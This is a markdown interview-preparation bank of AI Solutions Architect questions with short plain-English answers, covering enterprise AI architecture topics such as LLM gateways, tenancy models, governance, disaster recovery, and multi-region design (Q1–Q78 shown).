<!-- {% raw %} -->
# AI Solutions Architect — 1000 Interview Questions

**Target roles:** AI Solutions Architect, Principal AI Architect, Applied AI Architect, Forward Deployed Architect
**Target companies:** Microsoft, Amazon (AWS), OpenAI, Anthropic, Salesforce, Google (Cloud/DeepMind)

<!-- toc -->
<a id="contents"></a>

## Table of Contents — Question Count by Section

Every question has a simple-English **Answer** right below it. Click a topic to jump to it.

| Section | Topic | Range | Count |
|---|---|---|---|
| 1 | [Enterprise Architecture](#section-1) | 1–100 | 100 |
| 2 | [Claude](#section-2) | 101–190 | 90 |
| 3 | [GPT / Multi-Model](#section-3) | 191–260 | 70 |
| 4 | [RAG](#section-4) | 261–380 | 120 |
| 5 | [Agents](#section-5) | 381–490 | 110 |
| 6 | [APIs & Integration](#section-6) | 491–570 | 80 |
| 7 | [Security](#section-7) | 571–660 | 90 |
| 8 | [Cost Optimization](#section-8) | 661–740 | 80 |
| 9 | [Cloud & Infrastructure](#section-9) | 741–820 | 80 |
| 10 | [Design Patterns](#section-10) | 821–900 | 80 |
| 11 | [Whiteboard / System Design](#section-11) | 901–960 | 60 |
| 12 | [Company-Specific & Behavioral](#section-12) | 961–1000 | 40 |
| | **Total** | | **1000** |

**Appendices:** [A — Answer Frameworks](#appendix-a) · [B — Suggested Study Order](#appendix-b)

---
<!-- /toc -->

## How to use this bank

- **Foundational** questions are screen/recruiter-tech-screen level. Expect 2–4 minute answers.
- **Intermediate** questions are hiring-manager loop level. Expect a structured answer with trade-offs.
- **Advanced / Scenario** questions are panel and bar-raiser level. Expect a whiteboard, a diagram, or a decision framework.
- Tags like `[AWS]`, `[MSFT]`, `[ANTH]`, `[OAI]`, `[SFDC]`, `[GOOG]` mark questions weighted toward that company's loop style.
- For every scenario question, answer in this order: **clarify constraints → propose architecture → name the trade-off you accepted → state how you'd measure it.**

---

<a id="section-1"></a>

## Section 1 — Enterprise Architecture (Q1–Q100)

### 1.1 Foundational (Q1–Q30)

**Q1.** Define the difference between an AI reference architecture and an AI implementation architecture.

<!-- answer -->
> **Answer:**
>
> - A **reference architecture** is a reusable template: the standard building blocks, patterns, and rules for AI systems in a company (for example "every RAG app uses the gateway, the shared search service, and the eval service").
> - An **implementation architecture** is the specific design for one real system: exact services, versions, data sources, sizes, and settings.
>
> Think of it as a house style guide vs. the blueprint for one particular house.

**Q2.** What are the layers of a typical enterprise LLM platform, from data to user experience?

<!-- answer -->
> **Answer:** From bottom to top:
>
> 1. **Data layer:** source systems, data pipelines, document stores.
> 2. **Knowledge layer:** chunking, embeddings, vector/keyword indexes.
> 3. **Model layer:** model providers, AI gateway, routing.
> 4. **Orchestration layer:** prompts, RAG flows, agents, tools.
> 5. **Safety and governance:** guardrails, access control, audit.
> 6. **Experience layer:** chat UI, APIs, plugins in apps (Teams, Slack).
>
> Across all of them: observability, evaluation, security, and cost management.

**Q3.** What is the difference between an AI Center of Excellence and an AI platform team?

<!-- answer -->
> **Answer:**
>
> - **AI Center of Excellence (CoE):** a small group of experts that sets standards, shares best practices, trains people, and advises teams. It guides.
> - **AI platform team:** an engineering team that **builds and runs** shared tools and services (gateway, RAG service, eval tools). It builds.
>
> Many companies have both: the CoE decides "how we should do AI," and the platform team makes it easy to do it that way.

**Q4.** Explain the build-vs-buy decision for an enterprise LLM gateway.

<!-- answer -->
> **Answer:** **Buy (or open source)** when you need common features quickly — routing, keys, logging, rate limits, caching — and your team is small.
>
> **Build** when you have special needs: strict internal security rules, deep integration with your own identity and billing systems, or very high scale where a product does not fit.
>
> Common answer: start with an open-source or bought gateway and extend it with your own policies and cost tracking. Compare 3-year total cost, not just license price.

**Q5.** What is a capability map, and how would you build one for enterprise AI?

<!-- answer -->
> **Answer:** A capability map is a picture of **what the business needs to be able to do**, not which tools it uses.
>
> For enterprise AI:
>
> 1. List capabilities: document understanding, search, summarization, conversation, agents/automation, prediction, governance, evaluation.
> 2. For each, mark current maturity (none, pilot, production).
> 3. Map which use cases need each capability.
> 4. Highlight gaps and shared capabilities to build once.
>
> It helps decide what to build first and avoid duplicate work.

**Q6.** Which enterprise architecture framework (TOGAF, Zachman, ArchiMate) maps best to AI systems, and why?

<!-- answer -->
> **Answer:**
>
> - **TOGAF:** a method for planning and governing architecture (phases, governance). Good for the overall process.
> - **Zachman:** a classification grid (what, how, where, who, when, why). Good for completeness checks.
> - **ArchiMate:** a modeling language for diagrams.
>
> For AI, **TOGAF + ArchiMate** usually fits best: TOGAF for governance and roadmap, ArchiMate to draw AI components (models, data, agents) and how they connect. None of them has AI-specific parts, so add AI items like models, prompts, eval, and guardrails yourself.

**Q7.** What does "AI landing zone" mean in a cloud context?

<!-- answer -->
> **Answer:** An **AI landing zone** is a ready-made, secure cloud setup where teams can start building AI safely. It includes:
>
> - Accounts/subscriptions structure.
> - Networking (private endpoints, no public internet access).
> - Identity and access roles.
> - Approved AI services and models.
> - Guardrails: policies, logging, monitoring, cost controls.
>
> Teams get a safe "landing spot" instead of each setting up their own.

**Q8.** Define the boundary between an application team's responsibility and the AI platform team's responsibility.

<!-- answer -->
> **Answer:**
>
> - **AI platform team owns:** the gateway, model access, shared RAG and evaluation services, security controls, monitoring tools, and platform uptime.
> - **Application team owns:** the use case, prompts, business logic, UI, their test data, quality of their feature, and how users are supported.
>
> Rule: the platform owns "how AI is accessed safely"; the app team owns "what the AI does for users."

**Q9.** What is the difference between horizontal AI capabilities and vertical AI use cases?

<!-- answer -->
> **Answer:**
>
> - **Horizontal capabilities:** shared tools many teams can use — for example search over documents, summarization, a chat assistant, the AI gateway.
> - **Vertical use cases:** solutions for one business area — for example claims processing in insurance, or contract review in legal.
>
> Build horizontal capabilities once, then reuse them to build many vertical use cases faster.

**Q10.** Explain model lifecycle management in enterprise terms.

<!-- answer -->
> **Answer:** Model lifecycle management means managing a model from start to retirement:
>
> 1. **Select/approve** — test and approve the model.
> 2. **Deploy** — make it available with a pinned version.
> 3. **Monitor** — quality, cost, safety, drift.
> 4. **Update** — test new versions before switching.
> 5. **Retire** — move users off old versions before the provider removes them.
>
> All with records of who approved what and when.

**Q11.** What is a golden path in platform engineering, and what would an AI golden path include?

<!-- answer -->
> **Answer:** A **golden path** is the easy, recommended, pre-approved way to build something — with templates and tools that already follow the rules.
>
> An AI golden path might include:
>
> - A project template with gateway access, logging, and auth already set up.
> - Standard RAG and agent building blocks.
> - Prompt registry and eval tests in CI.
> - Guardrails and PII redaction on by default.
> - One-click deployment and dashboards.
>
> Teams that follow it get fast approval.

**Q12.** Describe the role of an API façade in front of multiple model providers.

<!-- answer -->
> **Answer:** An API façade is one simple, stable API that sits in front of many model providers. Apps call the façade, not the providers directly.
>
> It:
>
> - Hides differences between provider APIs.
> - Lets you switch or add providers without changing apps.
> - Adds shared features: auth, logging, rate limits, cost tracking, failover.
>
> It is a key part of an AI gateway.

**Q13.** What is the difference between an inference workload and a training workload from an architecture standpoint?

<!-- answer -->
> **Answer:**
>
> - **Inference** (using a model): runs all the time, must be fast and highly available, scales with user traffic, cost per request.
> - **Training** (building/fine-tuning a model): runs in big batch jobs, needs lots of GPUs for hours or days, latency does not matter, needs large datasets and experiment tracking.
>
> So inference needs autoscaling and reliability; training needs batch scheduling, big compute, and data pipelines.

**Q14.** Explain the distinction between fine-tuning, RAG, and prompt engineering as architectural choices.

<!-- answer -->
> **Answer:**
>
> - **Prompt engineering:** change the instructions. Cheapest and fastest. Try first.
> - **RAG:** give the model your own documents at question time. Use when the model needs private or fresh facts and you need citations.
> - **Fine-tuning:** train the model further on examples. Use for consistent style, format, or narrow tasks that prompting cannot fix. Costly to maintain, and not good for facts that change.
>
> Architecturally: prompting needs a prompt registry; RAG needs a data pipeline and index; fine-tuning needs training data, training jobs, and model hosting.

**Q15.** What is a system of record vs. a system of intelligence vs. a system of engagement?

<!-- answer -->
> **Answer:**
>
> - **System of record:** where official data lives (ERP, CRM, HR system).
> - **System of engagement:** where people interact (apps, portals, chat, email).
> - **System of intelligence:** the layer that analyzes data and gives insights or decisions (analytics, AI models, recommendations).
>
> AI usually sits in the system of intelligence, reads from systems of record, and shows results in systems of engagement.

**Q16.** What non-functional requirements matter most for a customer-facing LLM application?

<!-- answer -->
> **Answer:**
>
> - **Latency:** fast first response (streaming).
> - **Availability:** works even when a provider has problems.
> - **Safety:** no harmful or wrong content; guardrails.
> - **Privacy and security:** protect customer data.
> - **Accuracy/groundedness:** answers are correct and cited.
> - **Cost per conversation:** affordable at scale.
> - **Scalability:** handles traffic spikes.
> - **Observability:** you can see and fix problems.

**Q17.** Define tenancy models for enterprise AI: shared, siloed, pooled, bridge.

<!-- answer -->
> **Answer:**
>
> - **Shared:** all tenants use the same resources and data stores, separated by a tenant ID. Cheapest, weakest isolation.
> - **Siloed:** each tenant has its own resources. Strongest isolation, most costly.
> - **Pooled:** a mix — tenants share pools of resources (for example shared compute) but some parts are separate.
> - **Bridge:** some layers shared (like the app), others siloed (like the database per tenant).
>
> Pick based on security needs, cost, and tenant size.

**Q18.** What is the difference between logical and physical data isolation in an AI platform?

<!-- answer -->
> **Answer:**
>
> - **Logical isolation:** data shares the same database or index but is separated by rules (tenant IDs, filters, access policies). Cheaper, but a bug can leak data.
> - **Physical isolation:** data is in separate databases, indexes, accounts, or even servers. Stronger and easier to prove to auditors, but costs more.
>
> Use physical isolation for highly sensitive or regulated tenants.

**Q19.** Explain the concept of a "model registry" and what belongs in it.

<!-- answer -->
> **Answer:** A model registry is a catalog of all models the company uses or has built.
>
> It contains:
>
> - Model name, provider, and version.
> - Owner and approved uses.
> - Evaluation results and approval status.
> - Risk level and data allowed.
> - Deployment locations and status (active, deprecated).
> - Links to documentation (model cards) and training data (for your own models).

**Q20.** What does "human-in-the-loop" mean architecturally, not just conceptually?

<!-- answer -->
> **Answer:** Architecturally, it means the system has **real points where a human must act** before the flow continues:
>
> - A queue or task where items wait for review.
> - A UI showing what the AI proposes and why.
> - The workflow pauses (saved state) until approve/reject/edit.
> - Rules that decide which items need review (by risk or confidence).
> - Logs of who approved what.
> - Timeouts and escalation if no one acts.

**Q21.** What is an AI capability maturity model and what are its typical stages?

<!-- answer -->
> **Answer:** Typical stages:
>
> 1. **Exploring:** experiments, no rules.
> 2. **Piloting:** a few pilots, basic guidelines.
> 3. **Operational:** some use cases in production, shared platform starting, governance in place.
> 4. **Scaling:** many use cases, self-service platform, metrics, and cost control.
> 5. **Transforming:** AI built into core processes and products; continuous improvement.
>
> It helps a company see where it is and what to work on next.

**Q22.** Describe the difference between batch, near-real-time, and interactive AI workloads.

<!-- answer -->
> **Answer:**
>
> - **Batch:** process lots of data at once, results later (nightly document tagging). Cheap, uses batch APIs.
> - **Near-real-time:** results within seconds to minutes (enrich a ticket when created). Uses queues and streams.
> - **Interactive:** a user is waiting (chat). Needs low latency, streaming, and high availability.
>
> Each needs different infrastructure and cost strategies.

**Q23.** What is the role of a feature store in a GenAI-era architecture — is it still relevant?

<!-- answer -->
> **Answer:** A feature store keeps prepared data "features" (for example customer's spend last 30 days) for ML models, both for training and real-time use.
>
> In the GenAI era it is **still relevant** for:
>
> - Traditional ML models that still run (fraud, scoring).
> - Giving LLMs fresh, structured facts about a user or account as context.
>
> But for document knowledge, vector stores and RAG are used instead.

**Q24.** Explain the difference between an orchestration layer and an integration layer.

<!-- answer -->
> **Answer:**
>
> - **Integration layer:** connects systems so data can flow — APIs, connectors, message queues, data mapping (for example getting customer data from SAP).
> - **Orchestration layer:** decides the **order of steps and logic** — which services or AI calls to run, when, and what to do with results (for example: retrieve → call model → check → act).
>
> Integration moves data; orchestration directs the work.

**Q25.** What is a semantic layer and why does it matter for enterprise AI?

<!-- answer -->
> **Answer:** A semantic layer gives business meaning to raw data: clear names and definitions like "Revenue," "Active Customer," and how they are calculated.
>
> For AI it matters because:
>
> - LLMs understand business terms better than raw table names.
> - It makes generated queries correct and consistent.
> - Everyone (and every AI) uses the same definitions.

**Q26.** Define "shadow AI" and what architectural controls reduce it.

<!-- answer -->
> **Answer:** **Shadow AI** is when employees use AI tools that IT has not approved (for example pasting company data into a public chatbot).
>
> Controls that reduce it:
>
> - Provide **good approved tools** so people do not need others.
> - Network and DLP controls that block or warn on unapproved AI sites.
> - An AI gateway that makes approved access easy.
> - Clear policies and training.
> - Discovery tools that find unapproved AI usage.

**Q27.** What is the difference between an AI use case backlog and an AI roadmap?

<!-- answer -->
> **Answer:**
>
> - **Use case backlog:** a list of ideas and requests, with value and effort scores. It is a "to-do list."
> - **AI roadmap:** a plan over time — which use cases and platform capabilities will be delivered when, with dependencies, resources, and goals.
>
> The backlog feeds the roadmap after prioritization.

**Q28.** Explain the concept of a control plane vs. a data plane for AI services.

<!-- answer -->
> **Answer:**
>
> - **Control plane:** the management side — configuring models, routing rules, prompts, policies, quotas, and deployments. It changes slowly.
> - **Data plane:** the side that handles live requests — sending prompts to models, retrieval, streaming responses. It must be fast and always up.
>
> Keep them separate so the data plane keeps working even if the control plane has problems.

**Q29.** What architectural artifacts do you produce in the first 30 days of an enterprise engagement?

<!-- answer -->
> **Answer:**
>
> - Current-state map: systems, data sources, existing AI tools.
> - Stakeholder map and business goals.
> - Use case list with prioritization.
> - Target reference architecture diagram.
> - Key risks and constraints (security, compliance, data).
> - Architecture decision records (ADRs) for early decisions.
> - A short roadmap with first pilots.

**Q30.** How do you document an AI architecture so it survives your departure?

<!-- answer -->
> **Answer:**
>
> - Write **Architecture Decision Records (ADRs)**: what was decided, why, and the alternatives.
> - Keep clear diagrams at different levels (context, containers, components — the C4 model).
> - Store docs next to the code in Git, so they update together.
> - Document runbooks, data flows, and security controls.
> - Name owners for each part.
> - Keep it short and current, and review it regularly.

### 1.2 Intermediate (Q31–Q70)

**Q31.** How do you decide between a centralized AI platform and federated per-business-unit AI teams?

<!-- answer -->
> **Answer:**
>
> - **Centralized platform:** consistent security, less duplication, lower cost. Can become a bottleneck.
> - **Federated teams:** close to the business and faster for each unit. Risk of duplication and inconsistent controls.
>
> Decide by: company size, how different the business units' needs are, regulation level, and AI maturity. Most companies choose **hybrid**: a central platform with shared controls, plus federated teams that build use cases on top.

**Q32.** Design a governance model for 200 internal AI use cases at different maturity levels.

<!-- answer -->
> **Answer:**
>
> - Classify each use case by **risk tier** (low, medium, high) and **maturity** (idea, pilot, production).
> - Low risk: self-service with automatic checks.
> - Medium: light review.
> - High: full review board, testing, and monitoring.
> - Keep all 200 in a central AI inventory.
> - Re-review when use cases change or move to production.
> - Automate rules with policy-as-code in the platform.

**Q33.** How would you architect a multi-provider model strategy without vendor lock-in becoming multi-vendor chaos?

<!-- answer -->
> **Answer:**
>
> - Use **one AI gateway** so all providers are accessed the same way.
> - Approve a **small list** of providers and models (for example 2–3), not every model.
> - Standard evaluation so models are compared fairly.
> - Keep prompts portable and tested on backup models.
> - Route by use case with clear rules.
> - Central cost and usage tracking.
>
> This gives choice without chaos.

**Q34.** What is your approach to standardizing prompts as reusable enterprise assets?

<!-- answer -->
> **Answer:**
>
> - Store prompts in a **prompt registry** with versions, owners, and descriptions.
> - Build prompts from shared reusable blocks (safety rules, tone, formats).
> - Test every prompt with an eval set.
> - Review changes like code.
> - Share a library of approved prompt templates for common tasks.

**Q35.** How do you architect for model deprecation when a provider sunsets a model with 60 days' notice?

<!-- answer -->
> **Answer:**
>
> - Always know which apps use which model versions (from the gateway).
> - Keep an eval suite ready to test the replacement model quickly.
> - Have tested backup models for each use case.
> - Use the gateway to switch models without app changes.
> - Plan: week 1–2 test; week 3–4 fix prompts; week 5–6 canary and full switch.

**Q36.** Explain how you would introduce an AI gateway into an organization that already has an API gateway.

<!-- answer -->
> **Answer:**
>
> - Do not replace the API gateway — add the AI gateway **behind** it or next to it.
> - The API gateway still handles general API traffic and external access.
> - The AI gateway handles AI-specific needs: token-based limits, model routing, prompt logging, PII redaction, cost tracking.
> - Reuse the same identity system and logging.
> - Move AI traffic to it gradually.

**Q37.** How do you handle conflicting requirements between the security team and the product team on model access?

<!-- answer -->
> **Answer:**
>
> - Write down both sides' needs (security risks vs. product goals).
> - Find options that meet both, for example: allow the model but only through the gateway with PII redaction and logging; use a provider with zero data retention; start with non-sensitive data.
> - Use risk tiers: lower controls for low-risk data.
> - If no agreement, escalate to the governance board with a clear recommendation.

**Q38.** Design the intake and triage process for AI use case requests from the business.

<!-- answer -->
> **Answer:**
>
> 1. A simple intake form: problem, users, data, expected value.
> 2. Automatic risk tiering from the answers.
> 3. Quick triage meeting (weekly): value vs. effort vs. risk.
> 4. Decision: approve, send to self-service, park, or reject — with reasons.
> 5. Track everything in a backlog visible to the business.

**Q39.** How do you architect a system where some workloads must stay on-premises and others can use hosted APIs?

<!-- answer -->
> **Answer:**
>
> - Classify data and workloads by sensitivity.
> - **Sensitive** → on-premises or private models.
> - **Non-sensitive** → hosted APIs.
> - An AI gateway routes requests by data classification.
> - Same APIs and tools for both, so apps don't care where the model runs.
> - Secure private connectivity between on-prem and cloud.

**Q40.** What is your strategy for handling PII across an AI platform that spans multiple jurisdictions?

<!-- answer -->
> **Answer:**
>
> - Find and classify PII at ingestion and at the gateway.
> - Mask or tokenize PII before sending to models.
> - Keep data in its home region (regional deployments).
> - Apply rules per jurisdiction (GDPR, CCPA, etc.).
> - Limit access and log everything.
> - Support deletion requests across all stores.

**Q41.** How would you architect prompt and response logging without creating a compliance liability?

<!-- answer -->
> **Answer:**
>
> - Redact PII and secrets before logging.
> - Keep raw logs only briefly, encrypted, with restricted access.
> - Long-term audit logs store metadata, not full content.
> - Set retention periods per data type and delete automatically.
> - Log who accesses logs.

**Q42.** Describe how you'd structure environments (dev/test/stage/prod) for LLM applications where behavior is non-deterministic.

<!-- answer -->
> **Answer:**
>
> - **Dev:** fast experiments, small test sets, cheap models.
> - **Test:** automated eval suites with fixed datasets.
> - **Stage:** production-like data and models, full eval suite, load tests.
> - **Prod:** pinned model and prompt versions, monitoring, canary releases.
>
> Because outputs vary, test with evaluation scores and thresholds, not exact outputs.

**Q43.** How do you version a prompt, a model, and a retrieval index together as one deployable unit?

<!-- answer -->
> **Answer:**
>
> - Create a **release manifest**: code version + prompt version + model version + index version.
> - Store it in Git; deploy it as one unit.
> - Test the combination together.
> - Roll back by switching to the previous manifest.

**Q44.** How would you introduce evaluation gates into an existing enterprise CI/CD pipeline?

<!-- answer -->
> **Answer:**
>
> - Add an "eval" step to the pipeline after unit tests.
> - It runs the test set against the changed prompt/model/retrieval.
> - Compare results with the baseline; fail the build if scores drop beyond a threshold.
> - Show results in the pull request.
> - Run fast evals on every PR and full evals before release.

**Q45.** What does a disaster recovery plan look like for an AI application whose primary dependency is a third-party API?

<!-- answer -->
> **Answer:**
>
> - Second provider or region ready as a backup, with tested prompts.
> - Automatic failover in the gateway.
> - Cached answers and degraded modes (search only).
> - Backups of your own data (indexes, prompts, configs).
> - Clear RTO/RPO goals and regular failover tests.

**Q46.** How do you architect graceful degradation when the model provider is down?

<!-- answer -->
> **Answer:**
>
> - Detect the outage quickly (health checks, circuit breaker).
> - Switch to a backup model or provider.
> - If none: serve cached answers or plain search results.
> - Show a clear message to users.
> - Queue non-urgent work to process later.

**Q47.** Design a chargeback/showback model for AI consumption across business units.

<!-- answer -->
> **Answer:**
>
> - Tag every AI request with business unit and use case at the gateway.
> - Calculate cost per request.
> - **Showback:** monthly reports showing each unit's usage.
> - **Chargeback:** charge units from their budgets.
> - Include shared platform costs fairly (for example by usage share).
> - Budgets and alerts per unit.

**Q48.** How do you handle the architectural implications of a model that improves over time (silent upgrades)?

<!-- answer -->
> **Answer:**
>
> - **Pin model versions** where possible.
> - Run evaluations continuously to detect behavior changes.
> - Log the model version for every response.
> - Treat upgrades as releases: test first, then canary.
> - Monitor quality, cost, and latency after any change.

**Q49.** What is your approach to legacy integration when the target system has only SOAP endpoints?

<!-- answer -->
> **Answer:**
>
> - Build a small **adapter service** that calls SOAP and exposes simple REST/JSON endpoints (or MCP tools).
> - Translate XML to clean JSON with only the needed fields.
> - Handle auth, retries, and errors in the adapter.
> - AI tools call the adapter, never SOAP directly.

**Q50.** How would you architect an AI capability that must work for both internal employees and external customers?

<!-- answer -->
> **Answer:**
>
> - One shared core (models, RAG, tools), but **separate front doors** for employees and customers.
> - Different data access: employees see internal data; customers only public and their own data.
> - Different guardrails, prompts, and tone.
> - Separate authentication (SSO vs. customer login).
> - Separate rate limits and monitoring.

**Q51.** Explain how you'd manage the transition from pilot to production for 12 concurrent AI pilots.

<!-- answer -->
> **Answer:**
>
> - Score each pilot on value, readiness, and risk; pick the best to move forward; stop weak ones.
> - Define a production checklist (security, eval, monitoring, support).
> - Move pilots onto the shared platform.
> - Stagger launches so the team is not overloaded.
> - Assign owners and success metrics.

**Q52.** How do you decide which use cases should be agentic vs. a simple prompt chain?

<!-- answer -->
> **Answer:**
>
> - **Simple prompt chain:** the steps are known and fixed (extract → summarize → format). Cheaper, faster, easier to test.
> - **Agentic:** the steps depend on what is found, many tools are needed, and the path changes per request.
>
> Start with chains; use agents only when the flexibility is truly needed.

**Q53.** Describe your approach to reference architecture reuse across industries.

<!-- answer -->
> **Answer:**
>
> - Keep a **core reference architecture** that is the same across industries (gateway, RAG, eval, security).
> - Add **industry overlays**: compliance rules, data types, and integrations for healthcare, banking, etc.
> - Store patterns in a catalog with examples.
> - Update based on lessons from real projects.

**Q54.** How would you design an architecture review board process specifically for AI systems?

<!-- answer -->
> **Answer:**
>
> - Review board with architecture, security, data, and risk members.
> - AI-specific checklist: data use, model choice, evaluation results, guardrails, human oversight, cost, monitoring.
> - Risk-based: low-risk projects get light or automatic review.
> - Fast cadence (weekly) and clear timelines.
> - Record decisions as ADRs.

**Q55.** What architectural changes are needed when an assistant moves from read-only to write-capable?

<!-- answer -->
> **Answer:**
>
> - Add **authorization checks** for every write action.
> - Add **human approval** for risky actions.
> - Add **idempotency** and rollback plans.
> - Add **audit logs** for all changes.
> - Stronger prompt-injection defenses.
> - Limits on how many changes can be made.
> - More testing, including dry runs.

**Q56.** How do you architect for auditability when the system takes autonomous actions?

<!-- answer -->
> **Answer:**
>
> - Log every action with: who started it, the agent version, inputs, tool calls, results, and approvals.
> - Store logs in tamper-proof storage.
> - Link actions to the triggering request (trace ID).
> - Keep the model version and prompt version used.
> - Provide reports that answer "what did the AI do, and why."

**Q57.** Explain the trade-offs of embedding AI into an existing monolith vs. building a separate AI service.

<!-- answer -->
> **Answer:**
>
> - **Inside the monolith:** quick to start, easy data access, but hard to scale, update, or reuse AI features.
> - **Separate AI service:** independent scaling and deployment, reusable by other apps, clear ownership — but needs APIs and more ops.
>
> Usually choose a **separate AI service** that the monolith calls through an API.

**Q58.** How would you structure a data contract between the AI platform and source systems?

<!-- answer -->
> **Answer:** A data contract defines:
>
> - Which data the source provides (fields, types, formats).
> - How often it updates and how changes are sent.
> - Quality rules (no missing IDs, valid dates).
> - Permissions and classification for each field.
> - Owner and support contacts.
> - Versioning rules for changes.
>
> It is checked automatically so pipeline breaks are found early.

**Q59.** How do you architect for multi-language and multi-region from day one without over-engineering?

<!-- answer -->
> **Answer:**
>
> - Use **multilingual models and embeddings** from the start.
> - Keep text outside code (for translation).
> - Store a region field on data and users.
> - Use a design that can be deployed per region (infrastructure as code).
> - But only deploy to new regions when there is real demand.

**Q60.** What is your approach to managing context window growth as a scaling constraint?

<!-- answer -->
> **Answer:**
>
> - Track context size per request.
> - Retrieve fewer, better chunks.
> - Summarize long histories.
> - Load only needed tools.
> - Use prompt caching for stable parts.
> - Use long-context models only where needed.
> - Set budgets for each part of the context.

**Q61.** How would you architect a solution where the customer refuses to send any data to a third-party API?

<!-- answer -->
> **Answer:**
>
> - Use **self-hosted open models** in the customer's environment (their cloud or data center).
> - Or use a cloud provider's model service inside the customer's own cloud account with private networking, if that counts as "not third party."
> - All data, indexes, and logs stay in their environment.
> - Accept that model quality may be lower; test carefully.

**Q62.** Describe how you'd design an internal developer portal for AI capabilities.

<!-- answer -->
> **Answer:**
>
> - A portal listing all AI services, models, and tools with docs.
> - Self-service: get API keys, create projects from templates.
> - Examples and SDKs.
> - Usage and cost dashboards per team.
> - Guides on security and best practices.
> - Support channels.

**Q63.** How do you handle architectural drift between what was designed and what teams actually built?

<!-- answer -->
> **Answer:**
>
> - Compare the designs with what is running (diagrams vs. real cloud resources and gateway data).
> - Automated checks (policy-as-code) for key rules.
> - Regular architecture reviews.
> - Understand why teams changed things — maybe the design needs updating.
> - Agree on fixes or update the reference architecture.

**Q64.** What is your approach to standardizing observability across heterogeneous AI applications?

<!-- answer -->
> **Answer:**
>
> - Use **OpenTelemetry** everywhere with standard AI fields (model, tokens, cost, latency).
> - Route all model calls through the gateway for consistent logging.
> - Provide a shared SDK.
> - One central dashboard and alert setup.
> - Standard trace IDs across apps.

**Q65.** How would you architect a system where accuracy requirements differ by user segment?

<!-- answer -->
> **Answer:**
>
> - Route by user segment: high-accuracy segments use stronger models, more retrieval, verification steps, or human review.
> - Lower-need segments use faster, cheaper paths.
> - Set different quality targets and monitor them separately.

**Q66.** Explain how you would phase a three-year enterprise AI transformation into architectural milestones.

<!-- answer -->
> **Answer:**
>
> - **Year 1 – Foundation:** governance, AI gateway, first use cases, shared RAG and evaluation.
> - **Year 2 – Scale:** self-service platform, agents, many use cases, integrations.
> - **Year 3 – Transform:** AI built into core processes, automation, continuous improvement.
>
> Each year has measurable milestones and reviews.

**Q67.** How do you architect for the case where the business wants "one assistant for everything"?

<!-- answer -->
> **Answer:**
>
> - Build **one front door** (single assistant UI) that routes requests to **specialized skills or agents** (HR, IT, sales, etc.).
> - A router decides the intent.
> - Each skill has its own data, tools, and owner.
> - This feels like one assistant but stays maintainable.

**Q68.** What is the right architectural response to a business unit that has already bought a competing AI tool?

<!-- answer -->
> **Answer:**
>
> - Understand why they bought it and what it does well.
> - Integrate it into governance: security review, data rules, cost tracking.
> - If it fits, connect it to the platform (SSO, gateway, logging).
> - If it overlaps, plan to converge when the contract ends.
> - Avoid forcing a switch without good reasons.

**Q69.** How would you design the integration between an AI platform and an existing identity provider?

<!-- answer -->
> **Answer:**
>
> - Use **SSO (OIDC/SAML)** for user login.
> - Use the identity provider's **groups** for permissions in retrieval and tools.
> - Use **token exchange** to act as the user in other systems.
> - Sync user and group changes (SCIM).
> - Log all identities in audit logs.

**Q70.** How do you architect knowledge freshness guarantees across dozens of source systems?

<!-- answer -->
> **Answer:**
>
> - Define a freshness target per source.
> - Use change events (webhooks, CDC) where possible; scheduled delta sync elsewhere.
> - Track "last updated" per document.
> - Monitor lag and alert when it exceeds targets.
> - Show document dates in answers.

### 1.3 Advanced / Scenario (Q71–Q100)

**Q71.** `[MSFT]` A global bank wants an enterprise copilot across 40 internal systems. Whiteboard the architecture end to end.

<!-- answer -->
> **Answer:** **Architecture:**
>
> - **Identity:** Entra ID SSO; user identity passed to all systems.
> - **Connectors:** to the 40 systems (Graph for M365, APIs for others) with permissions.
> - **Knowledge:** indexing with permission filters (Azure AI Search).
> - **Models:** Azure OpenAI via an AI gateway with PII redaction and logging.
> - **Orchestration:** copilot agent that uses RAG for documents and tools for live data.
> - **Channels:** Teams and web.
> - **Governance:** audit logs, DLP, Purview labels, regulatory retention.
> - **Regions:** per jurisdiction for data residency.

**Q72.** `[AWS]` Design a multi-account AWS architecture for an AI platform serving 15 business units with strict blast-radius isolation.

<!-- answer -->
> **Answer:**
>
> - Use **AWS Organizations** with separate accounts per business unit (plus dev/prod per unit).
> - A shared **AI platform account** hosts the gateway and shared services; access via PrivateLink.
> - **Service Control Policies** limit regions, services, and allowed models.
> - Central logging and security accounts.
> - Each unit's data stays in its own account — a problem in one account does not affect others.
> - Cost tracking per account.

**Q73.** `[SFDC]` A customer runs Salesforce, SAP, and ServiceNow. Design the AI layer that spans all three without duplicating data.

<!-- answer -->
> **Answer:**
>
> - Do not copy all data into one big store.
> - Build **connectors/tools** that query Salesforce, SAP, and ServiceNow live, as the user.
> - Index only unstructured content (knowledge articles, docs) for RAG.
> - Use a shared ID mapping (customer, order) to join information.
> - The AI layer combines results at answer time.

**Q74.** `[GOOG]` Design an architecture that serves 10M consumer users with sub-second first-token latency across three continents.

<!-- answer -->
> **Answer:**
>
> - Deploy in regions on all three continents; route users to the nearest region.
> - Stream responses; use fast models.
> - Prompt caching and response caching.
> - Keep prompts short.
> - Autoscaling and reserved capacity for peaks.
> - Edge/CDN for static content; keep the AI call path short.

**Q75.** `[ANTH]` A customer wants to move from a single-prompt integration to a multi-agent system. Design the migration architecture.

<!-- answer -->
> **Answer:**
>
> - Step 1: measure the current single prompt with an eval set.
> - Step 2: split the work into steps (chain) and test.
> - Step 3: add an orchestrator with a few specialized agents only where needed.
> - Use structured messages, tracing, and limits.
> - Run old and new side by side; switch when the new version is better.

**Q76.** `[OAI]` A startup grew from 10 to 10,000 enterprise customers in a year. Re-architect their single-tenant deployment.

<!-- answer -->
> **Answer:**
>
> - Move from one deployment per customer to a **multi-tenant** platform with tenant IDs.
> - Keep a siloed option for large or regulated customers.
> - Shared services with per-tenant quotas, isolation, and encryption.
> - Automation for onboarding.
> - Migrate customers gradually.

**Q77.** Your reference architecture was approved but three teams built something else. What do you do architecturally and organizationally?

<!-- answer -->
> **Answer:**
>
> - **Architecturally:** compare what they built with the reference; check if it meets key rules (security, data). Decide what must change and what can stay.
> - **Organizationally:** talk to the teams to understand why. Maybe the reference was missing something or was too hard to use. Improve the reference, make the golden path easier, and set up regular reviews.

**Q78.** A regulator demands you reproduce the exact output a model gave a customer 14 months ago. Design for that requirement.

<!-- answer -->
> **Answer:**
>
> - Log the **full input**: prompt, retrieved documents (or exact versions), tool results, settings, model version, prompt version, and the full output.
> - Store in immutable storage for the required period.
> - Keep old versions of documents and prompts.
> - "Reproduce" means showing exactly what was given and what was returned — not re-running the model.

